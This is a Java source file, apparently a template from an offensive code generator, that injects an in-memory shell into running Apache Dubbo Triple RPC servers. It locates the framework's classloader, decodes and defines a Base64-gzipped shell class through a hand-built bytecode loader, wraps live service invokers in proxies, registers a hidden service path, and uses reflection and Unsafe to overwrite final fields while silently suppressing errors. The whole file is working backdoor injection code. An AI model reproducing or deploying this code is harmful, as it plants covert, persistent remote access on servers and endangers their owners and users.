package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.lang.reflect.Proxy;
import java.lang.invoke.MethodHandles;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Collection;
import java.util.Collections;
import java.util.IdentityHashMap;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class DubboTripleInjector implements InvocationHandler {

    private static String msg = "";
    private static boolean ok = false;

    private Object shell;
    private Object delegateInvoker;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public DubboTripleInjector() {
        if (ok) {
            return;
        }
        try {
            msg = inject() ? "[*] dubbo triple ready" : "[-] no active triple server/protocol found";
        } catch (Throwable t) {
            msg = "[-] dubbo triple inject failed: " + t.getClass().getName() + ": " + t.getMessage();
        }
        ok = true;
    }

    private DubboTripleInjector(Object shell, Object delegateInvoker) {
        this.shell = shell;
        this.delegateInvoker = delegateInvoker;
    }

    public String toString() {
        return msg;
    }

    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        String name = method.getName();
        if ("equals".equals(name) && args != null && args.length == 1) {
            return Boolean.valueOf(proxy == args[0]);
        }
        if ("hashCode".equals(name) && (args == null || args.length == 0)) {
            return Integer.valueOf(System.identityHashCode(proxy));
        }
        if ("toString".equals(name) && (args == null || args.length == 0)) {
            return "DubboTripleProxy[" + getClassName() + "]";
        }
        if ("invoke".equals(name) && args != null && args.length == 1) {
            Object invocation = args[0];
            Map<String, String> headers = extractHeaders(invocation);
            byte[] raw = extractRawPayload(invocation);
            if (raw != null) {
                Object[] out = new Object[1];
                if (shell != null && shell.equals(new Object[]{"triple", headers, raw, out}) && out[0] != null) {
                    Object res = buildRpcResult(invocation, out[0]);
                    if (res != null) {
                        return res;
                    }
                }
            }
            if (delegateInvoker != null) {
                return forwardInvoke(method, delegateInvoker, args);
            }
            return buildRpcResult(invocation, null);
        }
        if (delegateInvoker != null) {
            return forwardInvoke(method, delegateInvoker, args);
        }
        return null;
    }

    public boolean inject() throws Exception {
        ClassLoader cl = findTripleClassLoader();
        if (cl == null) {
            return false;
        }
        Object shellInstance = loadShell(cl);
        boolean injected = false;

        injected |= injectIntoTripleExporters(cl, shellInstance);
        injected |= registerPathResolverInvoker(cl, shellInstance);
        return injected;
    }

    private boolean injectIntoTripleExporters(ClassLoader cl, Object shellInstance) {
        boolean wrapped = false;
        try {
            Class<?> triCls = Class.forName("org.apache.dubbo.rpc.protocol.tri.TripleProtocol", false, cl);
            Class<?> protoIface = Class.forName("org.apache.dubbo.rpc.Protocol", false, cl);
            Class<?> invIface = Class.forName("org.apache.dubbo.rpc.Invoker", false, cl);

            List<Object> models = collectFrameworkModels(cl);
            for (int m = 0; m < models.size(); m++) {
                Object fw = models.get(m);
                try {
                    Object loader = fw.getClass().getMethod("getExtensionLoader", new Class[]{Class.class})
                            .invoke(fw, new Object[]{protoIface});
                    Object cached = getFieldValue(loader, "cachedInstances");
                    if (cached instanceof Map) {
                        Object holder = ((Map<?, ?>) cached).get("tri");
                        Object triProto = getFieldValue(holder, "value");
                        if (holder != null && triProto == null) {
                            triProto = holder;
                        }
                        if (triCls.isInstance(triProto)) {
                            wrapped |= wrapProtocol(triProto, invIface, cl, shellInstance);
                        }
                    }
                } catch (Throwable ignored) {
                }
            }
        } catch (Throwable ignored) {
        }
        return wrapped;
    }

    private boolean wrapProtocol(Object protocol, Class<?> invIface, ClassLoader cl, Object shellInstance) {
        boolean wrapped = false;
        Object exportersObj = getFieldValue(protocol, "exporterMap");
        if (!(exportersObj instanceof Map)) {
            return false;
        }
        Iterator<?> it = ((Map<?, ?>) exportersObj).values().iterator();
        while (it.hasNext()) {
            Object exporter = it.next();
            Field f = findField(exporter.getClass(), "invoker");
            if (f == null) continue;
            try {
                f.setAccessible(true);
                Object cur = f.get(exporter);
                if (cur == null) continue;
                if (Proxy.isProxyClass(cur.getClass()) && Proxy.getInvocationHandler(cur) instanceof DubboTripleInjector) {
                    wrapped = true;
                    continue;
                }
                Object proxy = Proxy.newProxyInstance(cl, new Class[]{invIface},
                        new DubboTripleInjector(shellInstance, cur));
                setFieldValue(exporter, f, proxy);
                wrapped = true;
            } catch (Throwable ignored) {
            }
        }
        return wrapped;
    }

    private boolean registerPathResolverInvoker(ClassLoader cl, Object shellInstance) {
        String[] resolverClassNames = new String[]{
                "org.apache.dubbo.rpc.PathResolver",
                "org.apache.dubbo.rpc.protocol.tri.PathResolver"
        };
        boolean registered = false;
        Class<?> invIface;
        try {
            invIface = Class.forName("org.apache.dubbo.rpc.Invoker", false, cl);
        } catch (Throwable ignored) {
            return false;
        }
        String path = normalizePath(getUrlPattern());

        for (int r = 0; r < resolverClassNames.length; r++) {
            try {
                Class<?> resolverCls = Class.forName(resolverClassNames[r], false, cl);
                List<Object> models = collectFrameworkModels(cl);
                for (int m = 0; m < models.size(); m++) {
                    try {
                        Object loader = models.get(m).getClass()
                                .getMethod("getExtensionLoader", new Class[]{Class.class})
                                .invoke(models.get(m), new Object[]{resolverCls});
                        Object resolver = loader.getClass().getMethod("getDefaultExtension", new Class[0])
                                .invoke(loader, new Object[0]);
                        if (resolver != null && addPathResolver(resolver, invIface, cl, shellInstance, path)) {
                            registered = true;
                        }
                    } catch (Throwable ignored) {
                    }
                }
                if (!registered) {
                    Class<?> loaderCls = Class.forName("org.apache.dubbo.common.extension.ExtensionLoader", false, cl);
                    Object loader = loaderCls.getMethod("getExtensionLoader", new Class[]{Class.class})
                            .invoke(null, new Object[]{resolverCls});
                    Object resolver = loader.getClass().getMethod("getDefaultExtension", new Class[0])
                            .invoke(loader, new Object[0]);
                    if (resolver != null && addPathResolver(resolver, invIface, cl, shellInstance, path)) {
                        registered = true;
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        return registered;
    }

    private static boolean addPathResolver(Object resolver, Class<?> invIface, ClassLoader cl,
                                           Object shellInstance, String path) {
        try {
            Object proxy = Proxy.newProxyInstance(cl, new Class[]{invIface},
                    new DubboTripleInjector(shellInstance, null));
            Method addMethod = resolver.getClass().getMethod("add", new Class[]{String.class, invIface});
            addMethod.invoke(resolver, new Object[]{path, proxy});
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static List<Object> collectFrameworkModels(ClassLoader cl) {
        List<Object> models = new ArrayList<Object>();
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        try {
            Class<?> fwCls = Class.forName("org.apache.dubbo.rpc.model.FrameworkModel", false, cl);
            Object fwList = fwCls.getMethod("getAllInstances", new Class[0]).invoke(null, new Object[0]);
            if (fwList instanceof Collection) {
                Iterator<?> it = ((Collection<?>) fwList).iterator();
                while (it.hasNext()) {
                    collectScopeTree(it.next(), models, seen);
                }
            }
            Class<?> appCls = Class.forName("org.apache.dubbo.rpc.model.ApplicationModel", false, cl);
            Object app = appCls.getMethod("defaultModel", new Class[0]).invoke(null, new Object[0]);
            collectScopeTree(app, models, seen);
        } catch (Throwable ignored) {
        }
        return models;
    }

    private static void collectScopeTree(Object scope, List<Object> models, Set<Object> seen) {
        if (scope == null || !seen.add(scope)) return;
        models.add(scope);
        collectNestedScopes(invokeOptional(scope, "getAllApplicationModels"), models, seen);
        collectNestedScopes(invokeOptional(scope, "getApplicationModels"), models, seen);
        collectNestedScopes(invokeOptional(scope, "getModuleModels"), models, seen);
        collectScopeTree(invokeOptional(scope, "getDefaultModule"), models, seen);
        collectScopeTree(invokeOptional(scope, "getInternalModule"), models, seen);
        collectScopeTree(invokeOptional(scope, "getInternalApplicationModel"), models, seen);
    }

    private static void collectNestedScopes(Object scopes, List<Object> models, Set<Object> seen) {
        if (!(scopes instanceof Collection)) return;
        Iterator<?> it = ((Collection<?>) scopes).iterator();
        while (it.hasNext()) {
            collectScopeTree(it.next(), models, seen);
        }
    }

    private static Object invokeOptional(Object target, String name) {
        if (target == null) return null;
        try {
            return target.getClass().getMethod(name, new Class[0]).invoke(target, new Object[0]);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static String normalizePath(String p) {
        if (p == null || p.length() == 0 || "/*".equals(p) || "{{urlPattern}}".equals(p)) {
            return "/noone.TripleService";
        }
        return p.startsWith("/") ? p : ("/" + p);
    }

    private static Map<String, String> extractHeaders(Object invocation) {
        Map<String, String> headers = new LinkedHashMap<String, String>();
        if (invocation == null) return headers;
        try {
            Method m = invocation.getClass().getMethod("getObjectAttachments", new Class[0]);
            Object obj = m.invoke(invocation, new Object[0]);
            if (obj instanceof Map) {
                Iterator<?> it = ((Map<?, ?>) obj).entrySet().iterator();
                while (it.hasNext()) {
                    Map.Entry<?, ?> e = (Map.Entry<?, ?>) it.next();
                    if (e.getKey() != null && e.getValue() != null) {
                        headers.put(String.valueOf(e.getKey()), String.valueOf(e.getValue()));
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return headers;
    }

    private static byte[] extractRawPayload(Object invocation) {
        if (invocation == null) return null;
        try {
            Method m = invocation.getClass().getMethod("getArguments", new Class[0]);
            Object obj = m.invoke(invocation, new Object[0]);
            if (obj instanceof Object[]) {
                Object[] args = (Object[]) obj;
                for (int i = 0; i < args.length; i++) {
                    if (args[i] instanceof byte[]) {
                        return (byte[]) args[i];
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return null;
    }

    private static Object buildRpcResult(Object invocation, Object value) {
        ClassLoader cl = invocation.getClass().getClassLoader();
        try {
            Class<?> asyncCls = Class.forName("org.apache.dubbo.rpc.AsyncRpcResult", false, cl);
            Class<?> invCls = Class.forName("org.apache.dubbo.rpc.Invocation", false, cl);
            Method factory = asyncCls.getMethod("newDefaultAsyncResult", new Class[]{Object.class, invCls});
            return factory.invoke(null, new Object[]{value, invocation});
        } catch (Throwable ignored) {
        }
        try {
            Class<?> appCls = Class.forName("org.apache.dubbo.rpc.AppResponse", false, cl);
            return appCls.getConstructor(new Class[]{Object.class}).newInstance(new Object[]{value});
        } catch (Throwable ignored) {
        }
        return null;
    }

    private ClassLoader findTripleClassLoader() {
        ClassLoader ctx = Thread.currentThread().getContextClassLoader();
        if (hasTripleClasses(ctx)) return ctx;
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread t : threads) {
            if (t == null) continue;
            if (hasTripleClasses(t.getContextClassLoader())) return t.getContextClassLoader();
            if (hasTripleClasses(t.getClass().getClassLoader())) return t.getClass().getClassLoader();
        }
        if (hasTripleClasses(getClass().getClassLoader())) return getClass().getClassLoader();
        return null;
    }

    private static boolean hasTripleClasses(ClassLoader cl) {
        if (cl == null) return false;
        try {
            Class.forName("org.apache.dubbo.rpc.protocol.tri.TripleProtocol", false, cl);
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private Object loadShell(ClassLoader cl) throws Exception {
        Class<?> clazz;
        try {
            clazz = cl.loadClass(getClassName());
        } catch (Throwable ignored) {
            byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
            clazz = defineInChildLoader(cl, getClassName(), raw);
        }
        return clazz.newInstance();
    }

    private static int loaderSequence;

    private static synchronized Class<?> defineInChildLoader(ClassLoader target, String name, byte[] bytes) throws Exception {
        String ownerName = DubboTripleInjector.class.getName();
        String helperName = ownerName + "$__Loader" + (++loaderSequence);
        byte[] helperBytes = buildDefineClassHelper(helperName.replace('.', '/'));
        Class<?> helperClass = defineHelperClass(helperName, helperBytes);
        Object loader = helperClass.getConstructor(new Class[]{ClassLoader.class}).newInstance(new Object[]{target});
        return (Class<?>) helperClass.getMethod("d", new Class[]{String.class, byte[].class})
                .invoke(loader, new Object[]{name, bytes});
    }

    private static Class<?> defineHelperClass(String name, byte[] bytes) throws Exception {
        ClassLoader ownerLoader = DubboTripleInjector.class.getClassLoader();
        try {
            Class<?> lookupType = Class.forName("java.lang.invoke.MethodHandles$Lookup");
            Method define = lookupType.getMethod("defineClass", new Class[]{byte[].class});
            return (Class<?>) define.invoke(MethodHandles.lookup(), new Object[]{bytes});
        } catch (ClassNotFoundException ignored) {
            return defineOnJava8(ownerLoader, name, bytes);
        } catch (NoSuchMethodException ignored) {
            return defineOnJava8(ownerLoader, name, bytes);
        } catch (InvocationTargetException error) {
            Throwable cause = error.getTargetException();
            if (cause instanceof LinkageError) {
                return Class.forName(name, false, ownerLoader);
            }
            throw asException(cause);
        }
    }

    private static Class<?> defineOnJava8(ClassLoader ownerLoader, String name, byte[] bytes) throws Exception {
        String spec = System.getProperty("java.specification.version", "");
        if (!"1.8".equals(spec)) {
            throw new IllegalStateException("MethodHandles.Lookup#defineClass is unavailable on Java " + spec);
        }
        Method defineClass = ClassLoader.class.getDeclaredMethod(
                "defineClass", new Class[]{String.class, byte[].class, Integer.TYPE, Integer.TYPE});
        defineClass.setAccessible(true);
        return (Class<?>) defineClass.invoke(ownerLoader, new Object[]{name, bytes, Integer.valueOf(0), Integer.valueOf(bytes.length)});
    }

    private static Exception asException(Throwable error) {
        return error instanceof Exception ? (Exception) error : new RuntimeException(error);
    }

    private static byte[] buildDefineClassHelper(String internalName) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        DataOutputStream dos = new DataOutputStream(baos);
        dos.writeInt(0xCAFEBABE);
        dos.writeShort(0);
        dos.writeShort(52);

        List<byte[]> cp = new ArrayList<byte[]>();
        cp.add(null);
        int cThis = addClass(cp, internalName);
        int cSuper = addClass(cp, "java/lang/ClassLoader");
        int uInit = addUtf8(cp, "<init>");
        int uInitDesc = addUtf8(cp, "(Ljava/lang/ClassLoader;)V");
        int nSuperInit = addNameAndType(cp, uInit, uInitDesc);
        int mSuperInit = addMethodref(cp, cSuper, nSuperInit);
        int uDefine = addUtf8(cp, "d");
        int uDefineDesc = addUtf8(cp, "(Ljava/lang/String;[B)Ljava/lang/Class;");
        int uParentDefine = addUtf8(cp, "defineClass");
        int uParentDefineDesc = addUtf8(cp, "(Ljava/lang/String;[BII)Ljava/lang/Class;");
        int nParentDefine = addNameAndType(cp, uParentDefine, uParentDefineDesc);
        int mParentDefine = addMethodref(cp, cSuper, nParentDefine);
        int uCode = addUtf8(cp, "Code");

        dos.writeShort(cp.size());
        for (int i = 1; i < cp.size(); i++) {
            dos.write(cp.get(i));
        }
        dos.writeShort(0x0021);
        dos.writeShort(cThis);
        dos.writeShort(cSuper);
        dos.writeShort(0);
        dos.writeShort(0);
        dos.writeShort(2);
        writeSimpleMethod(dos, uInit, uInitDesc, uCode, 2, 2, new byte[]{
                0x2a,
                0x2b,
                (byte) 0xb7, (byte) (mSuperInit >> 8), (byte) mSuperInit,
                (byte) 0xb1
        });
        writeSimpleMethod(dos, uDefine, uDefineDesc, uCode, 5, 3, new byte[]{
                0x2a,
                0x2b,
                0x2c,
                0x03,
                0x2c,
                (byte) 0xbe,
                (byte) 0xb7, (byte) (mParentDefine >> 8), (byte) mParentDefine,
                (byte) 0xb0
        });
        dos.writeShort(0);
        dos.flush();
        return baos.toByteArray();
    }

    private static void writeSimpleMethod(DataOutputStream dos, int nameIdx, int descIdx, int codeIdx,
                                          int maxStack, int maxLocals, byte[] code) throws IOException {
        dos.writeShort(0x0001);
        dos.writeShort(nameIdx);
        dos.writeShort(descIdx);
        dos.writeShort(1);
        dos.writeShort(codeIdx);
        dos.writeInt(12 + code.length);
        dos.writeShort(maxStack);
        dos.writeShort(maxLocals);
        dos.writeInt(code.length);
        dos.write(code);
        dos.writeShort(0);
        dos.writeShort(0);
    }

    private static int addUtf8(List<byte[]> cp, String s) throws IOException {
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        DataOutputStream d = new DataOutputStream(b);
        d.writeByte(1);
        byte[] utf = s.getBytes(StandardCharsets.UTF_8);
        d.writeShort(utf.length);
        d.write(utf);
        cp.add(b.toByteArray());
        return cp.size() - 1;
    }

    private static int addClass(List<byte[]> cp, String name) throws IOException {
        int u = addUtf8(cp, name);
        cp.add(new byte[]{7, (byte) (u >> 8), (byte) u});
        return cp.size() - 1;
    }

    private static int addNameAndType(List<byte[]> cp, int nameIdx, int descIdx) {
        cp.add(new byte[]{12, (byte) (nameIdx >> 8), (byte) nameIdx, (byte) (descIdx >> 8), (byte) descIdx});
        return cp.size() - 1;
    }

    private static int addMethodref(List<byte[]> cp, int clsIdx, int ntIdx) {
        cp.add(new byte[]{10, (byte) (clsIdx >> 8), (byte) clsIdx, (byte) (ntIdx >> 8), (byte) ntIdx});
        return cp.size() - 1;
    }

    private static Object forwardInvoke(Method method, Object target, Object[] args) throws Throwable {
        try {
            return method.invoke(target, args);
        } catch (InvocationTargetException e) {
            throw e.getTargetException();
        }
    }

    private static Field findField(Class<?> cls, String name) {
        while (cls != null && cls != Object.class) {
            try {
                return cls.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {
                cls = cls.getSuperclass();
            }
        }
        return null;
    }

    private static Object getFieldValue(Object target, String name) {
        if (target == null) return null;
        Field f = findField(target.getClass(), name);
        if (f == null) return null;
        try {
            f.setAccessible(true);
            return f.get(target);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static void setFieldValue(Object target, Field f, Object val) throws Exception {
        try {
            f.setAccessible(true);
            if (Modifier.isFinal(f.getModifiers())) {
                try {
                    Field mod = Field.class.getDeclaredField("modifiers");
                    mod.setAccessible(true);
                    mod.setInt(f, f.getModifiers() & ~Modifier.FINAL);
                } catch (Throwable ignored) {
                }
            }
            f.set(target, val);
            return;
        } catch (Throwable ignored) {
        }
        Class<?> unsafeType = Class.forName("sun.misc.Unsafe");
        Field theUnsafe = unsafeType.getDeclaredField("theUnsafe");
        theUnsafe.setAccessible(true);
        Object unsafe = theUnsafe.get(null);
        Object base = target;
        long offset;
        if (Modifier.isStatic(f.getModifiers())) {
            base = unsafeType.getMethod("staticFieldBase", new Class[]{Field.class}).invoke(unsafe, new Object[]{f});
            offset = ((Long) unsafeType.getMethod("staticFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{f})).longValue();
        } else {
            offset = ((Long) unsafeType.getMethod("objectFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{f})).longValue();
        }
        unsafeType.getMethod("putObject", new Class[]{Object.class, Long.TYPE, Object.class})
                .invoke(unsafe, new Object[]{base, Long.valueOf(offset), val});
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzip = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buf = new byte[4096];
            int n;
            while ((n = gzip.read(buf)) >= 0) {
                out.write(buf, 0, n);
            }
        } finally {
            gzip.close();
        }
        return out.toByteArray();
    }
}
